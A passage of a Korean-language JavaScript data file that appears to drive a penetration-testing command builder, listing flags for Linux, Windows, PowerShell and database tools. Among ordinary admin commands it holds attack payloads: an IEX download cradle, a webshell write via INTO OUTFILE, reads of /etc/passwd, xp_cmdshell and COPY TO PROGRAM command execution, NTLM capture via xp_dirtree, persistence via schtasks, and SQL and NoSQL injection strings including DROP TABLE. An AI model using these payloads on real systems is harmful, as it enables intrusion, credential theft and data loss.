          { id: '644', flag: '644', label: '소유자 읽기/쓰기·나머지 읽기', description: '일반 파일에 흔히 쓰이는 표준 권한입니다.' },
          { id: 'R', flag: '-R', label: '재귀 적용', description: '하위 디렉터리까지 모두 적용합니다.' },
          { id: '777', flag: '777', label: '전체 권한 부여', description: '모든 사용자에게 읽기·쓰기·실행 권한을 부여합니다 — 꼭 필요한 경우가 아니면 피해야 합니다.' },
          { id: 'suid', flag: 'u+s', label: 'SUID 설정', description: '실행 시 소유자 권한으로 동작하게 합니다 — 권한 상승에 악용될 수 있어 주의가 필요합니다.' },
        ],
      },
      {
        id: 'curl', name: 'curl', base: 'curl', targetPlaceholder: 'URL',
        options: [
          { id: 'X', flag: '-X', label: 'HTTP 메서드 지정', description: 'GET·POST 등 요청 방식을 지정합니다.', needsValue: true, placeholder: 'POST' },
          { id: 'H', flag: '-H', label: '요청 헤더 추가', description: '커스텀 헤더를 추가합니다.', needsValue: true, placeholder: "'Content-Type: application/json'" },
          { id: 'd', flag: '-d', label: '요청 본문 데이터 전송', description: 'POST 등의 본문 데이터를 지정합니다.', needsValue: true, placeholder: "'key=value'" },
          { id: 'L', flag: '-L', label: '리다이렉트 따라가기', description: '3xx 응답을 받으면 자동으로 다음 위치를 따라갑니다.' },
          { id: 'I', flag: '-I', label: '응답 헤더만 조회', description: '본문 없이 HEAD 요청으로 헤더만 확인합니다.' },
          { id: 'o', flag: '-o', label: '응답을 파일로 저장', description: '응답 본문을 지정한 파일에 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'u', flag: '-u', label: '기본 인증 자격증명 지정', description: "'사용자:비밀번호' 형식으로 기본 인증을 시도합니다.", needsValue: true, placeholder: '사용자:비밀번호' },
          { id: 'b', flag: '-b', label: '쿠키 전송', description: '요청에 포함할 쿠키 값을 지정합니다.', needsValue: true, placeholder: "'name=value'" },
          { id: 's', flag: '-s', label: '진행 상황 숨김', description: '스크립트에서 조용히 실행할 때 사용합니다.' },
          { id: 'v', flag: '-v', label: '상세 통신 로그', description: '요청·응답 헤더까지 모두 보여줍니다.' },
          { id: 'k', flag: '-k', label: 'SSL 인증서 검증 생략', description: '자체 서명 인증서 대상에도 접속을 허용합니다.' },
          { id: 'F', flag: '-F', label: 'multipart 파일 업로드', description: '폼의 파일 필드로 지정한 파일을 전송합니다.', needsValue: true, placeholder: 'file=@payload.php' },
          { id: 'A', flag: '-A', label: 'User-Agent 지정', description: '요청에 포함할 User-Agent 문자열을 지정합니다.', needsValue: true, placeholder: 'Mozilla/5.0' },
          { id: 'x', flag: '-x', label: '프록시 경유', description: 'Burp 프록시에서 요청을 관찰할 때 프록시 주소를 지정합니다.', needsValue: true, placeholder: 'http://127.0.0.1:8080' },
        ],
      },
      {
        id: 'ssh', name: 'ssh', base: 'ssh', targetPlaceholder: '사용자@호스트', stripUrlScheme: true,
        options: [
          { id: 'p', flag: '-p', label: '접속 포트 지정', description: '기본(22)이 아닌 포트로 접속합니다.', needsValue: true, placeholder: '포트' },
          { id: 'i', flag: '-i', label: '개인 키 파일 지정', description: '비밀번호 대신 사용할 개인 키 파일을 지정합니다.', needsValue: true, placeholder: '키 파일 경로' },
          { id: 'L', flag: '-L', label: '로컬 포트 포워딩', description: '원격지의 특정 포트를 로컬로 터널링합니다.', needsValue: true, placeholder: '로컬포트:대상호스트:대상포트' },
          { id: 'D', flag: '-D', label: '동적 포트 포워딩', description: 'SOCKS 프록시로 동작하는 동적 터널을 구성합니다.', needsValue: true, placeholder: '포트' },
          { id: 'N', flag: '-N', label: '원격 명령 없이 포워딩만 유지', description: '셸을 열지 않고 터널링 전용으로 접속합니다.' },
          { id: 'f', flag: '-f', label: '백그라운드로 전환', description: '접속 후 세션을 백그라운드로 보냅니다.' },
          { id: 'v', flag: '-v', label: '상세 디버그 출력', description: '접속 과정을 자세히 표시합니다.' },
        ],
      },
      {
        id: 'ls', name: 'ls', base: 'ls', targetPlaceholder: '경로(생략 시 현재 디렉터리)',
        options: [
          { id: 'l', flag: '-l', label: '상세 정보로 표시', description: '권한, 소유자, 크기, 수정일을 함께 보여줍니다.' },
          { id: 'a', flag: '-a', label: '숨김 파일 포함 표시', description: '.으로 시작하는 숨김 파일도 함께 표시합니다.' },
          { id: 'h', flag: '-h', label: '읽기 쉬운 용량 단위', description: '바이트 대신 KB·MB 등 사람이 읽기 쉬운 단위로 표시합니다.' },
          { id: 'R', flag: '-R', label: '재귀적으로 표시', description: '하위 디렉터리 내용까지 모두 표시합니다.' },
          { id: 't', flag: '-t', label: '수정 시간순 정렬', description: '최근에 수정된 파일부터 정렬해 보여줍니다.' },
        ],
      },
      {
        id: 'ps', name: 'ps', base: 'ps',
        options: [
          { id: 'aux', flag: '-aux', label: '모든 프로세스 상세 표시', description: '모든 사용자의 전체 프로세스를 상세히 보여줍니다.' },
          { id: 'ef', flag: '-ef', label: '표준 형식 전체 프로세스', description: '부모 프로세스 정보를 포함한 표준 형식으로 보여줍니다.' },
          { id: 'sort', flag: '--sort', label: '정렬 기준 지정', description: 'CPU·메모리 사용량 등 기준으로 정렬합니다.', needsValue: true, placeholder: '-%cpu' },
        ],
      },
      {
        id: 'tar', name: 'tar', base: 'tar', targetPlaceholder: '아카이브 파일명',
        options: [
          { id: 'c', flag: '-c', label: '새 아카이브 생성', description: '지정한 파일들을 묶어 새 아카이브를 만듭니다.' },
          { id: 'x', flag: '-x', label: '아카이브 추출', description: '아카이브 파일 내용을 풀어냅니다.' },
          { id: 'z', flag: '-z', label: 'gzip 압축 사용', description: '아카이브를 gzip으로 압축·해제합니다.' },
          { id: 'v', flag: '-v', label: '진행 상황 출력', description: '처리 중인 파일 목록을 화면에 표시합니다.' },
          { id: 'f', flag: '-f', label: '파일명 지정', description: '다른 옵션과 함께 아카이브 파일 이름을 지정합니다.', needsValue: true, placeholder: 'archive.tar.gz' },
        ],
      },
      {
        id: 'wget', name: 'wget', base: 'wget', targetPlaceholder: 'URL',
        options: [
          { id: 'r', flag: '-r', label: '재귀적으로 다운로드', description: '링크를 따라가며 사이트를 통째로 내려받습니다.' },
          { id: 'np', flag: '-np', label: '상위 디렉터리로 올라가지 않음', description: '재귀 다운로드 범위를 현재 경로 하위로 제한합니다.' },
          { id: 'O', flag: '-O', label: '저장 파일명 지정', description: '다운로드한 내용을 저장할 파일명을 지정합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'q', flag: '-q', label: '진행 상황 숨김', description: '다운로드 진행 표시 없이 조용히 실행합니다.' },
          { id: 'b', flag: '-b', label: '백그라운드로 다운로드', description: '다운로드를 백그라운드로 전환하고 로그 파일에 기록합니다.' },
        ],
      },
      {
        id: 'scp', name: 'scp', base: 'scp', targetPlaceholder: '원본경로 사용자@호스트:대상경로',
        options: [
          { id: 'r', flag: '-r', label: '디렉터리 전체 복사', description: '디렉터리와 그 안의 내용을 재귀적으로 복사합니다.' },
          { id: 'P', flag: '-P', label: '포트 지정', description: 'ssh와 달리 대문자 -P로 포트를 지정합니다.', needsValue: true, placeholder: '포트' },
          { id: 'i', flag: '-i', label: '개인 키 파일 지정', description: '비밀번호 대신 사용할 개인 키 파일을 지정합니다.', needsValue: true, placeholder: '키 파일 경로' },
        ],
      },
      {
        id: 'chown', name: 'chown', base: 'chown', targetPlaceholder: '사용자:그룹 대상',
        options: [
          { id: 'R', flag: '-R', label: '재귀 적용', description: '하위 디렉터리까지 모두 소유자를 변경합니다.' },
        ],
      },
      {
        id: 'tcpdump', name: 'tcpdump', base: 'tcpdump', targetPlaceholder: '필터 표현식(예: port 80)',
        options: [
          { id: 'i', flag: '-i', label: '캡처할 인터페이스 지정', description: '패킷을 캡처할 네트워크 인터페이스를 지정합니다.', needsValue: true, placeholder: 'eth0' },
          { id: 'n', flag: '-n', label: '이름 해석 생략', description: '주소·포트를 이름 대신 숫자로 표시합니다.' },
          { id: 'w', flag: '-w', label: '캡처 내용 파일 저장', description: '캡처한 패킷을 분석 도구에서 열 수 있는 파일로 저장합니다.', needsValue: true, placeholder: 'capture.pcap' },
          { id: 'c', flag: '-c', label: '지정 개수만 캡처 후 종료', description: '패킷 개수를 지정해 그만큼만 캡처하고 종료합니다.', needsValue: true, placeholder: '100' },
          { id: 'X', flag: '-X', label: '16진수·아스키로 함께 출력', description: '패킷 내용을 16진수와 아스키 문자로 함께 보여줍니다.' },
        ],
      },
      {
        id: 'sudo', name: 'sudo', base: 'sudo', targetPlaceholder: '실행할 명령',
        options: [
          { id: 'l', flag: '-l', label: '실행 가능한 sudo 권한 확인', description: '현재 사용자가 sudo로 실행할 수 있는 명령 목록을 확인합니다 — 권한 상승 가능 여부 점검에 자주 사용됩니다.' },
          { id: 'u', flag: '-u', label: '다른 사용자 권한으로 실행', description: 'root가 아닌 다른 사용자 권한으로 명령을 실행합니다.', needsValue: true, placeholder: '사용자명' },
        ],
      },
    ],
  },
  {
    id: 'windows',
    name: 'Windows 명령어',
    tools: [
      {
        id: 'whoami', name: 'whoami', base: 'whoami',
        options: [
          { id: 'priv', flag: '/priv', label: '현재 사용자 권한 목록 표시', description: '현재 사용자의 권한 목록을 표시합니다.' },
          { id: 'groups', flag: '/groups', label: '소속 그룹 목록 표시', description: '현재 사용자가 속한 그룹 목록을 표시합니다.' },
          { id: 'all', flag: '/all', label: '전체 정보 표시', description: '사용자·그룹·권한 정보를 모두 표시합니다.' },
        ],
      },
      {
        id: 'ipconfig', name: 'ipconfig', base: 'ipconfig',
        options: [
          { id: 'all', flag: '/all', label: '전체 어댑터 정보 표시', description: '모든 네트워크 어댑터의 상세 정보를 표시합니다.' },
          { id: 'flushdns', flag: '/flushdns', label: 'DNS 캐시 삭제', description: '로컬 DNS 캐시를 비웁니다.' },
          { id: 'release', flag: '/release', label: 'IP 주소 해제', description: '현재 할당된 IP 주소를 해제합니다.' },
          { id: 'renew', flag: '/renew', label: 'IP 주소 갱신', description: 'DHCP 서버에 새 IP 주소를 요청합니다.' },
        ],
      },
      {
        id: 'ping', name: 'ping', base: 'ping', targetPlaceholder: '대상 호스트', stripUrlScheme: true,
        options: [
          { id: 't', flag: '-t', label: '중단할 때까지 계속 전송', description: 'Ctrl+C로 멈출 때까지 계속 핑을 보냅니다.' },
          { id: 'n', flag: '-n', label: '전송 횟수 지정', description: '보낼 핑 패킷 개수를 지정합니다.', needsValue: true, placeholder: '4' },
          { id: 'l', flag: '-l', label: '패킷 크기 지정', description: '전송할 패킷 크기를 바이트 단위로 지정합니다.', needsValue: true, placeholder: '1024' },
        ],
      },
      {
        id: 'nslookup', name: 'nslookup', base: 'nslookup', targetPlaceholder: '조회할 도메인', stripUrlScheme: true,
        options: [
          { id: 'type', flag: '-type=', label: '조회할 레코드 종류 지정', description: 'MX, TXT, NS 등 조회할 DNS 레코드 종류를 지정합니다.', needsValue: true, placeholder: 'MX' },
          { id: 'server', flag: '', label: 'DNS 서버 직접 지정', description: '기본 리졸버 대신 지정한 DNS 서버에 질의합니다.', needsValue: true, placeholder: '8.8.8.8' },
        ],
      },
      {
        id: 'netstat-windows', name: 'netstat', base: 'netstat',
        options: [
          { id: 'a', flag: '-a', label: '모든 연결 표시', description: '모든 연결과 리슨 포트를 표시합니다.' },
          { id: 'n', flag: '-n', label: '숫자로 표시', description: '주소·포트를 이름 조회 없이 숫자로 표시합니다.' },
          { id: 'o', flag: '-o', label: 'PID 표시', description: '연결을 소유한 프로세스의 PID를 표시합니다.' },
          { id: 'b', flag: '-b', label: '실행 파일명 표시', description: '연결에 사용된 실행 파일명을 표시합니다 — 관리자 권한이 필요합니다.' },
        ],
      },
      {
        id: 'tasklist', name: 'tasklist', base: 'tasklist',
        options: [
          { id: 'v', flag: '/v', label: '자세한 정보 표시', description: '프로세스의 상세 정보를 함께 표시합니다.' },
          { id: 'svc', flag: '/svc', label: '서비스 목록 표시', description: '프로세스별로 실행 중인 서비스를 표시합니다.' },
          { id: 'fi', flag: '/fi', label: '필터 조건으로 검색', description: '특정 조건에 맞는 프로세스만 표시합니다.', needsValue: true, placeholder: '"IMAGENAME eq notepad.exe"' },
        ],
      },
      {
        id: 'net-user', name: 'net user', base: 'net user',
        note: '인자 없이 net user만 실행하면 로컬 사용자 계정 목록을 표시합니다.',
        options: [
          { id: 'domain', flag: '/domain', label: '도메인 계정 대상', description: '로컬이 아닌 도메인 계정을 대상으로 조회·작업합니다.' },
          { id: 'add', flag: '', label: '계정 추가', description: '사용자명·비밀번호 뒤에 /add를 붙여 새 계정을 만듭니다.', needsValue: true, placeholder: '사용자명 비밀번호 /add' },
          { id: 'delete', flag: '/delete', label: '계정 삭제', description: '지정한 계정을 삭제합니다. 계정 영향도를 확인한 승인된 범위에서만 사용합니다.', needsValue: true, placeholder: '사용자명' },
          { id: 'active-no', flag: '/active:no', label: '계정 비활성화', description: '지정한 사용자 계정의 로그인을 비활성화합니다.', needsValue: true, placeholder: '사용자명' },
        ],
      },
      {
        id: 'schtasks', name: 'schtasks', base: 'schtasks',
        options: [
          { id: 'query', flag: '/query', label: '예약 작업 목록 조회', description: '등록된 예약 작업 목록을 조회합니다.' },
          { id: 'create', flag: '/create', label: '새 예약 작업 등록', description: '지속성(persistence) 확보 목적으로도 자주 활용됩니다.', needsValue: true, placeholder: '/tn 이름 /tr 명령 /sc onlogon' },
          { id: 'delete', flag: '/delete', label: '예약 작업 삭제', description: '지정한 이름의 예약 작업을 삭제합니다.', needsValue: true, placeholder: '/tn 이름' },
        ],
      },
      {
        id: 'wmic', name: 'wmic', base: 'wmic', joiner: '\n',
        note: '항목마다 완전한 하위 명령 형태로 되어 있어, 선택하면 그대로 한 줄씩 나열됩니다.',
        options: [
          { id: 'qfe', flag: 'qfe', label: '설치된 보안 패치 목록 조회', description: '커널 익스플로잇 대상 확인에 자주 사용됩니다.' },
          { id: 'process', flag: 'process list brief', label: '실행 중인 프로세스 목록 조회', description: '현재 실행 중인 프로세스를 간략히 나열합니다.' },
          { id: 'product', flag: 'product get name,version', label: '설치된 프로그램 목록 조회', description: '설치된 소프트웨어 이름과 버전을 조회합니다.' },
          { id: 'useraccount', flag: 'useraccount get name,sid', label: '사용자 계정과 SID 조회', description: '로컬 사용자 계정과 보안 식별자(SID)를 조회합니다.' },
        ],
      },
      {
        id: 'sc', name: 'sc (서비스 제어)', base: 'sc', targetPlaceholder: '서비스명',
        options: [
          { id: 'query', flag: 'query', label: '서비스 상태 조회', description: '지정한 서비스의 현재 상태를 조회합니다.' },
          { id: 'qc', flag: 'qc', label: '서비스 설정 정보 조회', description: '서비스의 실행 파일 경로 등 설정 정보를 조회합니다.' },
          { id: 'config', flag: 'config', label: '서비스 설정 변경', description: '실행 파일 경로 등을 변경합니다 — 권한 상승에 악용되기도 합니다.' },
          { id: 'start', flag: 'start', label: '서비스 시작', description: '지정한 서비스를 시작합니다.' },
          { id: 'stop', flag: 'stop', label: '서비스 중지', description: '지정한 서비스를 중지합니다.' },
        ],
      },
      {
        id: 'icacls', name: 'icacls', base: 'icacls', targetPlaceholder: '대상 파일·디렉터리',
        options: [
          { id: 'grant', flag: '/grant', label: '권한 부여', description: '지정한 사용자에게 권한을 부여합니다.', needsValue: true, placeholder: '사용자명:(F)' },
          { id: 'deny', flag: '/deny', label: '권한 거부', description: '지정한 사용자의 권한을 거부합니다.', needsValue: true, placeholder: '사용자명:(F)' },
          { id: 'reset', flag: '/reset', label: '기본 권한으로 초기화', description: '상속된 기본 권한으로 되돌립니다.' },
        ],
      },
      {
        id: 'certutil', name: 'certutil', base: 'certutil',
        options: [
          { id: 'urlcache', flag: '-urlcache -split -f', label: '파일 다운로드', description: '원격 URL에서 파일을 받아옵니다 — 다운로드 우회 수단으로도 자주 언급됩니다.', needsValue: true, placeholder: 'URL 저장파일명' },
          { id: 'decode', flag: '-decode', label: 'Base64 디코딩', description: '인코딩된 파일을 원본으로 디코딩합니다.', needsValue: true, placeholder: '입력파일 출력파일' },
          { id: 'encode', flag: '-encode', label: 'Base64 인코딩', description: '파일을 Base64로 인코딩합니다.', needsValue: true, placeholder: '입력파일 출력파일' },
          { id: 'hashfile', flag: '-hashfile', label: '파일 해시 계산', description: '파일 무결성 확인에 쓰이며 LOLBin 탐지 맥락에서도 관찰될 수 있습니다. 승인된 진단 범위에서만 사용합니다.', needsValue: true, placeholder: '파일경로 SHA256' },
        ],
      },
      {
        id: 'powershell', name: 'PowerShell 기본 명령어', base: '', joiner: '\n',
        note: 'PowerShell 콘솔 안에서 입력하는 대표적인 명령(cmdlet)들입니다.',
        options: [
          { id: 'get-process', flag: 'Get-Process', label: '프로세스 목록 조회', description: '실행 중인 프로세스 목록을 조회합니다.' },
          { id: 'get-service', flag: 'Get-Service', label: '서비스 목록 조회', description: '서비스 목록과 상태를 조회합니다.' },
          { id: 'get-localuser', flag: 'Get-LocalUser', label: '로컬 사용자 계정 조회', description: '로컬 사용자 계정 목록을 조회합니다.' },
          { id: 'get-childitem', flag: 'Get-ChildItem -Recurse -Force', label: '숨김 파일 포함 재귀 목록 조회', description: '숨김 파일까지 포함해 하위 디렉터리를 모두 나열합니다.' },
          { id: 'invoke-webrequest', flag: 'Invoke-WebRequest -Uri 대상URL -OutFile 파일명', label: '파일 다운로드', description: '지정한 URL에서 파일을 내려받아 저장합니다.' },
          { id: 'set-executionpolicy', flag: 'Set-ExecutionPolicy Bypass -Scope Process', label: '스크립트 실행 제한 우회', description: '현재 프로세스에서만 스크립트 실행 정책을 무시합니다.' },
          { id: 'iex-download', flag: "IEX (New-Object Net.WebClient).DownloadString('<URL>')", label: 'IEX 다운로드 크레이들', description: '원격 스크립트를 메모리에서 실행하는 동작을 탐지합니다. 승인된 진단 범위에서만 사용합니다.' },
          { id: 'get-localgroupmember', flag: 'Get-LocalGroupMember -Group Administrators', label: '로컬 그룹 멤버 조회', description: '지정한 로컬 그룹의 구성원을 확인합니다.' },
          { id: 'securestring', flag: 'ConvertTo-SecureString -AsPlainText -Force', label: 'SecureString 변환', description: '테스트용 평문 값을 SecureString으로 변환하는 자격증명 처리 동작을 확인합니다.' },
        ],
      },
      {
        id: 'systeminfo', name: 'systeminfo', base: 'systeminfo',
        options: [
          { id: 'remote-system', flag: '/S', label: '원격 시스템 조회', description: '권한이 있는 원격 Windows 시스템의 정보를 조회합니다.', needsValue: true, placeholder: '\\\\HOST' },
        ],
        note: '옵션 없이 실행하면 OS 버전, 패치 내역, 하드웨어 정보 등 시스템 전체 정보를 출력합니다.',
      },
      {
        id: 'reg-query', name: 'reg query', base: 'reg query',
        options: [
          { id: 'key', flag: '', label: '조회할 키 경로', description: '조회할 레지스트리 키의 전체 경로를 지정합니다.', needsValue: true, placeholder: 'HKLM\\Software\\...' },
          { id: 's', flag: '/s', label: '재귀 조회', description: '하위 키까지 모두 조회합니다.' },
          { id: 'v', flag: '/v', label: '특정 값 조회', description: '키 안의 특정 값 이름만 조회합니다.', needsValue: true, placeholder: '값 이름' },
        ],
      },
    ],
  },
  {
    id: 'database',
    name: '데이터베이스 (SQL)',
    tools: [
      {
        id: 'mysql-recon', name: 'MySQL 점검 명령어', base: '', joiner: '\n',
        note: '기본 SELECT 문법보다는 실제 점검에서 자주 쓰는 정보 수집용 구문 위주입니다.',
        options: [
          { id: 'version', flag: 'SELECT @@version;', label: 'DBMS 버전 확인', description: '연결된 MySQL 서버의 버전 정보를 확인합니다.' },
          { id: 'current-user', flag: 'SELECT current_user();', label: '현재 접속 계정 확인', description: '현재 로그인된 데이터베이스 계정을 확인합니다.' },
          { id: 'show-databases', flag: 'SHOW DATABASES;', label: '데이터베이스 목록', description: '서버에 존재하는 전체 데이터베이스 이름을 나열합니다.' },
          { id: 'list-tables', flag: 'SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE();', label: '테이블 목록 조회', description: '현재 데이터베이스의 테이블 이름을 조회합니다.' },
          { id: 'list-columns', flag: "SELECT column_name FROM information_schema.columns WHERE table_name='대상테이블';", label: '컬럼 목록 조회', description: '지정한 테이블의 컬럼 이름을 조회합니다(대상테이블을 실제 이름으로 바꿔서 사용).' },
          { id: 'secure-file-priv', flag: 'SELECT @@secure_file_priv;', label: '파일 기능 경로 사전 확인', description: 'LOAD_FILE/INTO OUTFILE이 허용되는 디렉터리 설정을 먼저 확인합니다.' },
          { id: 'show-grants', flag: 'SHOW GRANTS;', label: '현재 권한 확인', description: '현재 계정에 부여된 권한을 확인합니다.' },
          { id: 'mysql-users', flag: 'SELECT user,host FROM mysql.user;', label: '계정 목록 조회', description: '시스템 계정 테이블에서 등록된 사용자와 접속 호스트를 확인합니다.' },
          { id: 'load-file', flag: "SELECT LOAD_FILE('/etc/passwd');", label: '서버 파일 읽기 시도', description: 'FILE 권한이 있는 계정에서 서버의 로컬 파일을 읽어올 수 있는지 확인합니다.' },
          { id: 'into-outfile', flag: "SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/shell.php';", label: '웹셸 파일 쓰기 시도', description: 'FILE 권한과 웹 루트 쓰기 권한이 있을 때 웹셸을 심을 수 있는지 확인합니다.' },
        ],
      },
      {
        id: 'mssql-recon', name: 'MSSQL 점검 명령어', base: '', joiner: '\n',
        options: [
          { id: 'version', flag: 'SELECT @@version;', label: 'DBMS 버전 확인', description: '연결된 MSSQL 서버의 버전 정보를 확인합니다.' },
          { id: 'current-user', flag: 'SELECT SYSTEM_USER;', label: '현재 접속 계정 확인', description: '현재 로그인된 데이터베이스 계정을 확인합니다.' },
          { id: 'is-sysadmin', flag: "SELECT IS_SRVROLEMEMBER('sysadmin');", label: '관리자 권한 여부 확인', description: '현재 계정이 sysadmin 권한을 가졌는지 확인합니다.' },
          { id: 'list-databases', flag: 'SELECT name FROM sys.databases;', label: '데이터베이스 목록 조회', description: '서버에 존재하는 전체 데이터베이스 이름을 나열합니다.' },
          { id: 'list-tables', flag: 'SELECT table_name FROM information_schema.tables;', label: '테이블 목록 조회', description: '현재 데이터베이스의 테이블 이름을 조회합니다.' },
          { id: 'xp-cmdshell-enable', flag: "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;", label: 'xp_cmdshell 활성화 시도', description: '활성화되면 OS 명령 실행이 가능해집니다(높은 권한 필요).' },
          { id: 'xp-cmdshell-exec', flag: "EXEC xp_cmdshell 'whoami';", label: 'OS 명령 실행 시도', description: 'xp_cmdshell이 활성화된 경우 서버의 OS 명령을 실행합니다.' },
          { id: 'linked-servers', flag: 'EXEC sp_linkedservers;', label: '연결된 서버 목록 조회', description: '다른 DB 서버로 피벗할 수 있는지 확인합니다.' },
          { id: 'xp-dirtree', flag: 'EXEC master..xp_dirtree ?', label: 'UNC 경로 참조 점검', description: 'NTLM 해시 캡처·SSRF 유사 외부 참조 여부를 확인합니다. 승인된 진단 범위에서만 사용합니다.', needsValue: true, placeholder: '\\\\진단서버\\공유' },
        ],
      },
      {
        id: 'postgres-recon', name: 'PostgreSQL 점검 명령어', base: '', joiner: '\n',
        note: "\\l, \\dt는 psql 콘솔 전용 메타 명령이고 나머지는 일반 SQL 구문입니다.",
        options: [
          { id: 'version', flag: 'SELECT version();', label: 'DBMS 버전 확인', description: '연결된 PostgreSQL 서버의 버전 정보를 확인합니다.' },
          { id: 'current-user', flag: 'SELECT current_user;', label: '현재 접속 계정 확인', description: '현재 로그인된 데이터베이스 계정을 확인합니다.' },
          { id: 'is-superuser', flag: 'SELECT usesuper FROM pg_user WHERE usename=current_user;', label: '관리자 권한 여부 확인', description: '현재 계정이 슈퍼유저 권한을 가졌는지 확인합니다.' },
          { id: 'list-databases', flag: '\\l', label: '데이터베이스 목록 조회', description: 'psql 콘솔에서 데이터베이스 목록을 조회하는 메타 명령입니다.' },
          { id: 'list-tables', flag: '\\dt', label: '테이블 목록 조회', description: 'psql 콘솔에서 테이블 목록을 조회하는 메타 명령입니다.' },
          { id: 'list-roles', flag: 'SELECT rolname FROM pg_roles;', label: '역할 목록 조회', description: 'PostgreSQL에 등록된 역할 이름을 확인합니다.' },
          { id: 'read-file', flag: "SELECT pg_read_file('/etc/passwd');", label: '서버 파일 읽기 시도', description: '슈퍼유저 권한이 있을 때 서버의 로컬 파일을 읽을 수 있습니다.' },
          { id: 'copy-program', flag: "COPY (SELECT '') TO PROGRAM 'id';", label: 'OS 명령 실행 시도', description: 'COPY ... TO PROGRAM으로 명령 실행을 시도합니다(슈퍼유저 권한 필요).' },
        ],
      },
      {
        id: 'sql-injection', name: 'SQL Injection 테스트 구문 (DB 연동 환경)', base: '', joiner: '\n',
        note: '실제 DB에 연결된 환경에서 쓰는 엔진별 구문 모음입니다. 범용 페이로드는 "페이로드 빌더" 카테고리의 SQL Injection 페이로드를 참고하십시오.',
        options: [
          { id: 'auth-bypass', flag: "' OR '1'='1' -- ", label: '인증 우회 시도', description: '항상 참이 되는 조건으로 로그인 폼 등의 인증 로직 우회 여부를 확인합니다.' },
          { id: 'union-columns', flag: "' UNION SELECT NULL,NULL-- ", label: 'UNION 기반 컬럼 수 확인', description: 'NULL 개수를 늘려가며 원본 쿼리의 컬럼 수를 추정합니다.' },
          { id: 'blind-boolean', flag: "' AND 1=1-- 그리고 ' AND 1=2--", label: '블라인드 SQLi(불리언 기반)', description: '참/거짓 조건에 따라 응답이 달라지는지 비교해 인젝션 가능성을 판단합니다.' },
          { id: 'blind-time', flag: "' AND SLEEP(5)-- ", label: '블라인드 SQLi(시간 기반)', description: '응답 지연 여부로 인젝션 가능성을 판단합니다(MySQL 기준).' },
          { id: 'error-based', flag: "' AND 1=CONVERT(int,(SELECT @@version))-- ", label: '에러 기반 정보 노출 유도', description: '타입 변환 에러 메시지에 정보가 노출되는지 확인합니다(MSSQL 기준).' },
          { id: 'stacked', flag: "'; DROP TABLE 대상테이블;--", label: '스태킹 쿼리 테스트', description: '세미콜론으로 쿼리를 이어붙일 수 있는지 확인합니다 — 실제 대상에는 절대 실행하지 마세요.' },
        ],
      },
      {
        id: 'nosql-injection', name: 'NoSQL Injection 테스트 구문 (MongoDB)', base: '', joiner: '\n',
        note: '주로 JSON 형태의 쿼리 파라미터에 그대로 대입해 응답 변화를 관찰하는 방식입니다.',
        options: [
          { id: 'auth-bypass-ne', flag: '{"username": {"$ne": null}, "password": {"$ne": null}}', label: '인증 우회 시도', description: '$ne 연산자로 조건을 무력화해 로그인 우회 여부를 확인합니다.' },
          { id: 'auth-bypass-regex', flag: '{"username": "admin", "password": {"$regex": "^a"}}', label: '정규식 기반 우회 시도', description: '$regex로 값을 한 글자씩 추측하며 인증 우회를 시도합니다.' },
          { id: 'gt-blind', flag: '{"password": {"$gt": ""}}', label: '블라인드 NoSQLi(비교 연산자)', description: '$gt/$lt 연산자로 참/거짓을 유도해 데이터를 추정합니다.' },
          { id: 'js-injection', flag: "'; return true; var x='", label: '서버 사이드 JS 인젝션 시도', description: '$where 등 JavaScript가 실행되는 구문에 삽입해 로직 우회를 시도합니다.' },
          { id: 'where-time-blind', flag: '{"$where":"sleep(5000)"}', label: '시간 기반 블라인드 점검', description: '$where 조건의 지연 실행 여부를 관찰해 시간 기반 취약성을 확인합니다.' },
        ],
      },
    ],
  },
]
